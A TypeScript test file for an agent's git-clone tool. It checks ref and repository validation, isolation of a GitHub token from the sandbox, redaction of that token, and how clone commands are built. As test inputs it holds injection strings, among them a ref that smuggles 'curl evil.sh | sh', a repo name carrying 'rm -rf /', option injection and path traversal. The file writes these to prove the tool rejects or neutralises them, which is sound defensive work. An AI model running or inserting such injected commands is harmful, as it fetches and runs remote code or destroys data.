import { afterEach, describe, expect, it, vi } from "vitest";
import { gzipSync } from "node:zlib";
import { packTar } from "../clone-tar.js";
import type { ExecResult, Executor } from "../../executors/interface.js";
import { buildCloneCommand } from "../../executors/git-clone-command.js";
import { createGitCloneTool, isValidRef, isValidRepo } from "../git-clone.js";

const TOKEN = "ghs_supersecrettoken000000000000000000";

/**
 * Executor stub that records every exec() command and cloneRepo() call, so the
 * assertions below are about exactly what would reach the sandbox.
 */
const cloneWorkers = new WeakMap<Executor, Executor>();

function stubExecutor() {
  const commands: string[] = [];
  const clones: Array<{ url: string; path: string; ref?: string; password?: string }> = [];
  const executor: Executor = {
    init: vi.fn(async () => {}),
    isReady: () => true,
    getWorkspacePath: () => "/workspace",
    exec: vi.fn(async (command: string) => {
      commands.push(command);
      if (command.includes("test -d")) return { stdout: "present\n", stderr: "", code: 0 };
      return { stdout: "abc1234 initial commit", stderr: "", code: 0 };
    }),
    writeFile: vi.fn(async () => {}),
    readFile: vi.fn(async () => ""),
    destroy: vi.fn(async () => {}),
    hasNativeGit: () => true,
    // Mirror the real executors: build the actual command and record it, so
    // assertions about what reaches the shell exercise the protected path
    // rather than passing vacuously.
    cloneRepo: vi.fn(async (url, path, options) => {
      clones.push({ url, path, ref: options?.ref, password: options?.password });
      const { command } = buildCloneCommand({
        url,
        dest: path,
        ref: options?.ref,
        username: options?.username,
        password: options?.password,
      });
      commands.push(command);
    }),
  };
  const source = gzipSync(
    packTar([
      { path: "repository", type: "directory" },
      { path: "repository/.git", type: "directory" },
    ]),
  );
  const worker: Executor = {
    ...executor,
    getWorkspacePath: () => "/worker",
    exec: vi.fn(async (command: string) => ({
      stdout: command.includes("du -sk")
        ? "1"
        : command.includes("wc -c")
          ? String(source.length)
          : "",
      stderr: "",
      code: 0,
    })),
    readFile: vi.fn(async () => source.toString("base64")),
    destroy: vi.fn(async () => {}),
  };
  // Record credentialed clone calls on the private worker, never the session.
  worker.cloneRepo = executor.cloneRepo;
  executor.cloneRepo = vi.fn(async () => {
    throw new Error("Session clone must not receive a credential");
  });
  cloneWorkers.set(executor, worker);
  return { executor, commands, clones, worker };
}

afterEach(() => vi.unstubAllGlobals());

function stubTokenFetch() {
  vi.stubGlobal(
    "fetch",
    vi.fn(
      async () =>
        new Response(JSON.stringify({ token: TOKEN, github_username: "octocat" }), {
          status: 200,
        }),
    ),
  );
}

async function run(params: { label: string; repo: string; ref?: string }) {
  const { executor, commands, clones } = stubExecutor();
  stubTokenFetch();
  const tool = createGitCloneTool(
    "ws_1",
    "http://ui.test",
    executor,
    () => cloneWorkers.get(executor)!,
  );
  const result = await tool.execute({} as never, params as never);
  const text = result.content.map((c) => ("text" in c ? c.text : "")).join("\n");
  return { text, commands, clones };
}

/** Clones, fails the git identity step, then answers the checkout check with `check`. */
async function runWithFailedIdentity(
  check: (executor: Executor) => Promise<ExecResult>,
  signal?: AbortSignal,
) {
  const { executor } = stubExecutor();
  const exec = vi.mocked(executor.exec).getMockImplementation()!;
  vi.mocked(executor.exec).mockImplementation(async (command, options) => {
    if (command.includes("git config")) return { stdout: "", stderr: "", code: 1 };
    if (command.includes("test -d")) return check(executor);
    return exec(command, options);
  });
  stubTokenFetch();
  const result = await createGitCloneTool(
    "ws_1",
    "http://ui.test",
    executor,
    () => cloneWorkers.get(executor)!,
  ).execute("call", { label: "clone", repo: "org/repo" }, signal);
  return result.content.map((c) => ("text" in c ? c.text : "")).join("\n");
}

describe("ref validation", () => {
  it("keeps a successful clone usable and surfaces a worker cleanup warning", async () => {
    const { executor, worker } = stubExecutor();
    vi.mocked(worker.destroy).mockRejectedValue(new Error("cleanup failed"));
    stubTokenFetch();
    const result = await createGitCloneTool(
      "ws_1",
      "http://ui.test",
      executor,
      () => worker,
    ).execute("call", { label: "clone", repo: "org/repo" });
    const text = result.content.map((c) => ("text" in c ? c.text : "")).join("\n");
    expect(text).toContain("Cloned org/repo");
    expect(text).toContain("Warning: Clone cleanup was not confirmed");
    expect(text).not.toContain("Clone failed");
    expect(executor.exec).toHaveBeenCalledWith(
      expect.stringContaining("git log -1"),
      expect.anything(),
    );
  });

  it.each([
    ['main" ; curl evil.sh | sh ; "', "shell metacharacters"],
    ["--upload-pack=evil", "leading dash is parsed by git as an option"],
    ["../../etc/passwd", "path traversal"],
    ["feature/", "trailing slash"],
    ["refs/heads/x.lock", ".lock suffix"],
    // git check-ref-format structural rules
    ["/main", "leading slash gives an empty component"],
    ["foo//bar", "empty component"],
    ["foo/.bar", "component starting with a dot"],
    ["foo.", "trailing dot"],
    ["a/b.lock", ".lock on any component"],
    ["main@{1}", "reflog syntax"],
    ["@", "bare @"],
    ["", "empty"],
    ["a b", "space"],
    ["a~1", "tilde"],
    ["a^2", "caret"],
    ["a:b", "colon"],
    ["a?b", "question mark"],
    ["a*b", "asterisk"],
    ["a[b", "open bracket"],
    ["a\\b", "backslash"],
  ])("rejects %j (%s)", (ref) => {
    expect(isValidRef(ref)).toBe(false);
  });

  it.each([
    "main",
    "v1.2.3",
    "feature/my-branch",
    "release-2026.08",
    "a1b2c3d4e5f6",
    // Git permits these; they never reach a shell, so they must not be rejected.
    "feature/foo+bar",
    "release=v1",
    "topic@review",
    "list,of,things",
    "user.name/feature",
  ])("accepts legitimate ref %j", (ref) => {
    expect(isValidRef(ref)).toBe(true);
  });
});

describe("git-legal refs that look dangerous", () => {
  // git permits $ ( ) and backticks in ref names. We accept them, because
  // safety comes from the transport, not the character set: the ref is passed
  // in GIT_REF and referenced as "$GIT_REF", and the shell does not re-expand
  // the *value* of a variable. Rejecting them would break valid branches for
  // no security gain.
  it.each(["$(id)", "`id`", "a$b"])("accepts %j but never expands it", (ref) => {
    expect(isValidRef(ref)).toBe(true);
    const { command, env } = buildCloneCommand({ url: "u", dest: "d", ref });
    expect(command).not.toContain(ref);
    expect(command).toContain('"$GIT_REF"');
    expect(env.GIT_REF).toBe(ref);
  });
});

describe("repo validation", () => {
  it.each(["owner/repo; rm -rf /", "owner/../../etc", "owner", "a/b/c", "own er/repo"])(
    "rejects %j",
    (repo) => {
      expect(isValidRepo(repo)).toBe(false);
    },
  );

  it.each(["traceroot-ai/traceroot", "owner/repo.name", "a_b/c-d"])("accepts %j", (repo) => {
    expect(isValidRepo(repo)).toBe(true);
  });
});

describe("git_clone tool", () => {
  it("never hands the installation credential to the session executor", async () => {
    const { executor } = stubExecutor();
    stubTokenFetch();
    const tool = createGitCloneTool(
      "ws_1",
      "http://ui.test",
      executor,
      () => cloneWorkers.get(executor)!,
    );
    const result = await tool.execute(
      {} as never,
      { label: "x", repo: "traceroot-ai/traceroot" } as never,
    );
    expect(JSON.stringify(vi.mocked(executor.cloneRepo).mock.calls)).not.toContain(TOKEN);
    expect(JSON.stringify(result.content)).toContain("Cloned");
    expect(JSON.stringify(vi.mocked(executor.exec).mock.calls)).not.toContain(TOKEN);
    expect(JSON.stringify(vi.mocked(executor.writeFile).mock.calls)).not.toContain(TOKEN);
  });

  it("refuses a hostile ref without touching the sandbox", async () => {
    const { text, clones } = await run({
      label: "x",
      repo: "traceroot-ai/traceroot",
      ref: 'main" ; curl evil.sh | sh ; "',
    });
    expect(text).toContain("Invalid ref");
    expect(clones).toHaveLength(0);
  });

  it("refuses a hostile repo without touching the sandbox", async () => {
    const { text, clones } = await run({ label: "x", repo: "owner/repo; rm -rf /" });
    expect(text).toContain("Invalid repository");
    expect(clones).toHaveLength(0);
  });

  it("clones a legitimate repo through cloneRepo", async () => {
    const { clones } = await run({
      label: "x",
      repo: "traceroot-ai/traceroot",
      ref: "feature/my-branch",
    });
    expect(clones).toHaveLength(1);
    expect(clones[0].url).toBe("https://github.com/traceroot-ai/traceroot.git");
    expect(clones[0].ref).toBe("feature/my-branch");
  });

  it("reports a clone failure with the token redacted", async () => {
    const { executor } = stubExecutor();
    (cloneWorkers.get(executor)!.cloneRepo as ReturnType<typeof vi.fn>).mockRejectedValueOnce(
      new Error(`fatal: could not read Username for 'https://x-access-token:${TOKEN}@github.com'`),
    );
    stubTokenFetch();
    const tool = createGitCloneTool(
      "ws_1",
      "http://ui.test",
      executor,
      () => cloneWorkers.get(executor)!,
    );
    const result = await tool.execute(
      {} as never,
      {
        label: "x",
        repo: "traceroot-ai/traceroot",
      } as never,
    );
    const text = result.content.map((c) => ("text" in c ? c.text : "")).join("\n");
    expect(text).toContain("Clone failed");
    expect(text).toContain("[REDACTED]");
    expect(text).not.toContain(TOKEN);
  });

  it("cancels a pending token request with the turn, before any clone starts", async () => {
    const { executor, clones } = stubExecutor();
    const fetchMock = vi.fn(
      (_url: string, init?: RequestInit) =>
        new Promise<Response>((_resolve, reject) => {
          init?.signal?.addEventListener("abort", () => reject(init.signal!.reason));
        }),
    );
    vi.stubGlobal("fetch", fetchMock);
    const controller = new AbortController();

    const outcome = expect(
      createGitCloneTool(
        "ws_1",
        "http://ui.test",
        executor,
        () => cloneWorkers.get(executor)!,
      ).execute("call", { label: "x", repo: "org/repo" }, controller.signal),
    ).rejects.toThrow("aborted");
    await vi.waitFor(() => expect(fetchMock).toHaveBeenCalled());
    controller.abort();

    await outcome;
    expect(clones).toHaveLength(0);
    expect(executor.exec).not.toHaveBeenCalled();
  });

  it("ends as aborted, not as a failed clone, when the turn stops during the clone", async () => {
    const { executor } = stubExecutor();
    const controller = new AbortController();
    vi.mocked(cloneWorkers.get(executor)!.cloneRepo).mockImplementation(async () => {
      controller.abort();
      throw new Error("clone killed");
    });
    stubTokenFetch();
    await expect(
      createGitCloneTool(
        "ws_1",
        "http://ui.test",
        executor,
        () => cloneWorkers.get(executor)!,
      ).execute("call", { label: "x", repo: "org/repo" }, controller.signal),
    ).rejects.toThrow("aborted");
  });

  it("rejects an oversized token response and closes an unread error response", async () => {
    const { executor, clones } = stubExecutor();
    const clone = () =>
      createGitCloneTool(
        "ws_1",
        "http://ui.test",
        executor,
        () => cloneWorkers.get(executor)!,
      ).execute("call", { label: "x", repo: "org/repo" });
    vi.stubGlobal(
      "fetch",
      vi.fn(async () => new Response(JSON.stringify({ token: "x".repeat(65 * 1024) }))),
    );
    await expect(clone()).rejects.toThrow("size limit");

    const cancel = vi.fn();
    vi.stubGlobal(
      "fetch",
      vi.fn(async () => new Response(new ReadableStream({ cancel }), { status: 404 })),
    );
    await clone();
    expect(cancel).toHaveBeenCalled();
    expect(clones).toHaveLength(0);
  });

  it("returns a clear message when no GitHub App is installed", async () => {
    const { executor, clones } = stubExecutor();
    vi.stubGlobal(
      "fetch",
      vi.fn(async () => new Response("nope", { status: 404 })),
    );
    const tool = createGitCloneTool(
      "ws_1",
      "http://ui.test",
      executor,
      () => cloneWorkers.get(executor)!,
    );
    const result = await tool.execute(
      {} as never,
      {
        label: "x",
        repo: "traceroot-ai/traceroot",
      } as never,
    );
    const text = result.content.map((c) => ("text" in c ? c.text : "")).join("\n");
    expect(text).toContain("No GitHub App installed");
    expect(clones).toHaveLength(0);
  });

  it("leaves no credential in the sandbox once the clone is done", async () => {
    const { executor, clones } = stubExecutor();
    stubTokenFetch();
    const tool = createGitCloneTool(
      "ws_1",
      "http://ui.test",
      executor,
      () => cloneWorkers.get(executor)!,
    );
    await tool.execute({} as never, { label: "x", repo: "traceroot-ai/traceroot" } as never);
    // Only the private clone worker receives the credential; the session receives an archive.
    expect(clones).toHaveLength(1);
    expect(clones[0].password).toBe(TOKEN);
    const execCalls = (executor.exec as ReturnType<typeof vi.fn>).mock.calls;
    expect(JSON.stringify(execCalls)).not.toContain(TOKEN);
    expect(
      JSON.stringify((executor.writeFile as ReturnType<typeof vi.fn>).mock.calls),
    ).not.toContain(TOKEN);
    expect(execCalls.map((c) => String(c[0])).join("\n")).not.toMatch(/\bgh\b/);
  });

  it.each([
    ["git log", "the commit could not be read"],
    ["git config", "the git identity could not be set"],
  ])("keeps a finished clone when %s fails afterwards", async (failing, warning) => {
    for (const fail of [
      async () => ({ stdout: "", stderr: "boom", code: 1 }),
      async () => {
        throw new Error("sandbox connection lost");
      },
    ]) {
      const { executor } = stubExecutor();
      const exec = vi.mocked(executor.exec).getMockImplementation()!;
      vi.mocked(executor.exec).mockImplementation((command, options) =>
        command.includes(failing) ? fail() : exec(command, options),
      );
      stubTokenFetch();
      const result = await createGitCloneTool(
        "ws_1",
        "http://ui.test",
        executor,
        () => cloneWorkers.get(executor)!,
      ).execute("call", { label: "x", repo: "org/repo" });
      const text = result.content.map((c) => ("text" in c ? c.text : "")).join("\n");

      expect(text).toContain("Cloned org/repo to /workspace/repos/org_repo");
      expect(text).toContain(`Warning: ${warning}. The checkout is available`);
      // One failing step must not skip the other.
      const commands = vi.mocked(executor.exec).mock.calls.map(([command]) => command);
      for (const step of ["git log", "git config"]) {
        expect(commands).toContainEqual(expect.stringContaining(step));
      }
    }
  });

  it("reports two failed steps as separate problems", async () => {
    const { executor } = stubExecutor();
    const exec = vi.mocked(executor.exec).getMockImplementation()!;
    vi.mocked(executor.exec).mockImplementation((command, options) =>
      /git (log|config)/.test(command)
        ? Promise.resolve({ stdout: "", stderr: "boom", code: 1 })
        : exec(command, options),
    );
    stubTokenFetch();
    const result = await createGitCloneTool(
      "ws_1",
      "http://ui.test",
      executor,
      () => cloneWorkers.get(executor)!,
    ).execute("call", { label: "x", repo: "org/repo" });
    const text = result.content.map((c) => ("text" in c ? c.text : "")).join("\n");

    expect(text).toContain(
      "Warning: the commit could not be read. Separately, the git identity could not be set. The checkout is available",
    );
  });

  it("does not warn about a clone whose follow-up steps succeed", async () => {
    const { text } = await run({ label: "x", repo: "org/repo" });
    expect(text).toContain("Commit: abc1234 initial commit");
    expect(text).not.toContain("Warning");
  });

  it("does not vouch for a clone whose sandbox is gone", async () => {
    const { executor } = stubExecutor();
    const exec = vi.mocked(executor.exec).getMockImplementation()!;
    vi.mocked(executor.exec).mockImplementation(async (command, options) => {
      if (!command.includes("git log")) return exec(command, options);
      executor.isReady = () => false;
      throw new Error("The sandbox and its files are gone");
    });
    stubTokenFetch();
    await expect(
      createGitCloneTool(
        "ws_1",
        "http://ui.test",
        executor,
        () => cloneWorkers.get(executor)!,
      ).execute("call", { label: "x", repo: "org/repo" }),
    ).rejects.toThrow("The sandbox and its files are gone");
  });

  it("does not vouch for a clone when the container was deleted", async () => {
    // Docker stays "ready" and reports a missing container as a failed command.
    const { executor } = stubExecutor();
    const exec = vi.mocked(executor.exec).getMockImplementation()!;
    let deleted = false;
    vi.mocked(executor.exec).mockImplementation(async (command, options) => {
      if (command.includes("git log")) deleted = true;
      return deleted
        ? { stdout: "", stderr: "Error: No such container", code: 1 }
        : exec(command, options);
    });
    stubTokenFetch();
    const result = await createGitCloneTool(
      "ws_1",
      "http://ui.test",
      executor,
      () => cloneWorkers.get(executor)!,
    ).execute("call", { label: "x", repo: "org/repo" });
    const text = result.content.map((c) => ("text" in c ? c.text : "")).join("\n");
    expect(text).toContain("Clone failed");
    expect(text).not.toContain("The checkout is available");
  });

  it("does not vouch for a clone whose directory is missing", async () => {
    const text = await runWithFailedIdentity(async () => ({
      stdout: "missing\n",
      stderr: "",
      code: 0,
    }));
    expect(text).toContain("Clone failed");
    expect(text).not.toContain("The checkout is available");
  });

  it("vouches for a clone whose directory is found", async () => {
    const text = await runWithFailedIdentity(async () => ({
      stdout: "present\n",
      stderr: "",
      code: 0,
    }));
    expect(text).toContain("Cloned org/repo");
    expect(text).toContain("the git identity could not be set");
    expect(text).toContain("The checkout is available; do not retry the clone.");
  });

  it.each([
    [
      "times out",
      "Command timed out after 30s",
      async () => ({ stdout: "", stderr: "Command timed out after 30s", code: 1 }),
    ],
    [
      "loses its connection",
      "socket hang up",
      async () => {
        throw new Error("socket hang up");
      },
    ],
    [
      "loses only its own process",
      "process not found",
      async () => {
        throw Object.assign(new Error("process not found"), {
          statusCode: 404,
          code: "PROCESS_NOT_FOUND",
        });
      },
    ],
  ])("keeps the clone when the checkout check %s", async (_, reason, check) => {
    const text = await runWithFailedIdentity(check);
    expect(text).toContain("Cloned org/repo");
    expect(text).not.toContain("Clone failed");
    expect(text).toContain("the git identity could not be set");
    expect(text).toContain("Check that /workspace/repos/org_repo exists before cloning again");
    expect(text).toContain(reason);
    expect(text).not.toContain("The checkout is available");
  });

  it("does not vouch for a clone when the sandbox goes during the checkout check", async () => {
    await expect(
      runWithFailedIdentity(async (executor) => {
        executor.isReady = () => false;
        throw new Error("The sandbox and its files are gone");
      }),
    ).rejects.toThrow("The sandbox and its files are gone");
  });

  it.each(["statusCode", "status"])("fails the call on a deleted sandbox (%s)", async (field) => {
    // These executors stay "ready" after the provider deletes their sandbox.
    const { executor } = stubExecutor();
    const exec = vi.mocked(executor.exec).getMockImplementation()!;
    let deleted = false;
    vi.mocked(executor.exec).mockImplementation(async (command, options) => {
      if (command.includes("git log")) deleted = true;
      if (!deleted) return exec(command, options);
      throw Object.assign(new Error("sandbox sbx-1 not found"), { [field]: 404 });
    });
    stubTokenFetch();
    await expect(
      createGitCloneTool(
        "ws_1",
        "http://ui.test",
        executor,
        () => cloneWorkers.get(executor)!,
      ).execute("call", { label: "x", repo: "org/repo" }),
    ).rejects.toThrow("sandbox sbx-1 not found");
  });

  it.each(["git log", "git config"])(
    "keeps the clone when the provider has only forgotten %s",
    async (forgotten) => {
      const { executor } = stubExecutor();
      const exec = vi.mocked(executor.exec).getMockImplementation()!;
      vi.mocked(executor.exec).mockImplementation(async (command, options) => {
        if (!command.includes(forgotten)) return exec(command, options);
        throw Object.assign(new Error("exec not found"), { status: 404, code: "NOT_FOUND" });
      });
      stubTokenFetch();
      const result = await createGitCloneTool(
        "ws_1",
        "http://ui.test",
        executor,
        () => cloneWorkers.get(executor)!,
      ).execute("call", { label: "x", repo: "org/repo" });
      const text = result.content.map((c) => ("text" in c ? c.text : "")).join("\n");
      expect(text).toContain("Cloned org/repo");
      expect(text).toContain("The checkout is available; do not retry the clone.");
    },
  );

  it("gives every step after the clone a time limit and the turn's signal", async () => {
    const { executor } = stubExecutor();
    const exec = vi.mocked(executor.exec).getMockImplementation()!;
    vi.mocked(executor.exec).mockImplementation(async (command, options) =>
      command.includes("git config") ? { stdout: "", stderr: "", code: 1 } : exec(command, options),
    );
    stubTokenFetch();
    const { signal } = new AbortController();
    await createGitCloneTool(
      "ws_1",
      "http://ui.test",
      executor,
      () => cloneWorkers.get(executor)!,
    ).execute("call", { label: "x", repo: "org/repo" }, signal);
    for (const step of ["git log", "git config", "test -d"]) {
      const call = vi.mocked(executor.exec).mock.calls.find(([command]) => command.includes(step));
      expect(call?.[1]).toMatchObject({ timeout: 30, signal });
    }
  });

  it.each(["returns a failed command", "throws"])(
    "ends the call when the turn is stopped and the check %s",
    async (how) => {
      const turn = new AbortController();
      await expect(
        runWithFailedIdentity(async () => {
          turn.abort(new Error("turn stopped"));
          if (how === "throws") throw new Error("Command aborted");
          return { stdout: "", stderr: "", code: 1 };
        }, turn.signal),
      ).rejects.toThrow("turn stopped");
    },
  );

  it("never puts the token in a shell command", async () => {
    const { commands } = await run({ label: "x", repo: "traceroot-ai/traceroot", ref: "main" });
    for (const command of commands) {
      expect(command).not.toContain(TOKEN);
    }
  });
});

describe("buildCloneCommand", () => {
  it("keeps every caller value out of the command string", () => {
    const { command, env } = buildCloneCommand({
      url: "https://github.com/o/r.git",
      dest: "/workspace/repos/o_r",
      ref: 'main" ; id ; "',
      password: TOKEN,
    });
    expect(command).not.toContain(TOKEN);
    expect(command).not.toContain("id ;");
    expect(command).not.toContain("/workspace/repos/o_r");
    expect(command).toContain('"$GIT_REF"');
    expect(command).toContain('"$GIT_URL"');
    expect(env.GIT_PASSWORD).toBe(TOKEN);
  });

  it("uses -- so a ref can never be read as an option", () => {
    const { command } = buildCloneCommand({ url: "u", dest: "d" });
    expect(command).toContain('-- "$GIT_URL" "$GIT_DEST"');
  });

  it.each(["29b242d1b96aab9ac17e37350e6c7dc54033f61b", "29B242D1B96AAB9AC17E37350E6C7DC54033F61B"])(
    "fetches only the commit for the full SHA %s",
    (ref) => {
      const { command, env } = buildCloneCommand({ url: "u", dest: "d", ref });
      expect(command).not.toContain(" clone ");
      expect(command).toContain('fetch --depth 1 --no-tags origin "$GIT_REF"');
      expect(command).toContain("checkout --detach FETCH_HEAD");
      expect(command).not.toContain(ref);
      expect(env.GIT_REF).toBe(ref);
      // Every git process runs without inherited credential helpers and hooks.
      expect(command.match(/git -c credential\.helper= -c core\.hooksPath=/g)).toHaveLength(4);
    },
  );

  it("clones full history then checks out for a short commit SHA", () => {
    const { command } = buildCloneCommand({ url: "u", dest: "d", ref: "a1b2c3d4e5f6" });
    expect(command).toContain(" clone ");
    expect(command).toContain('checkout "$GIT_REF"');
    expect(command).not.toContain("--depth");
    expect(command).not.toContain("--branch");
  });

  it("neutralizes inherited credential helpers and repo hooks", () => {
    const { command } = buildCloneCommand({ url: "u", dest: "d" });
    expect(command).toContain("credential.helper=");
    expect(command).toContain("core.hooksPath=/dev/null");
  });
});
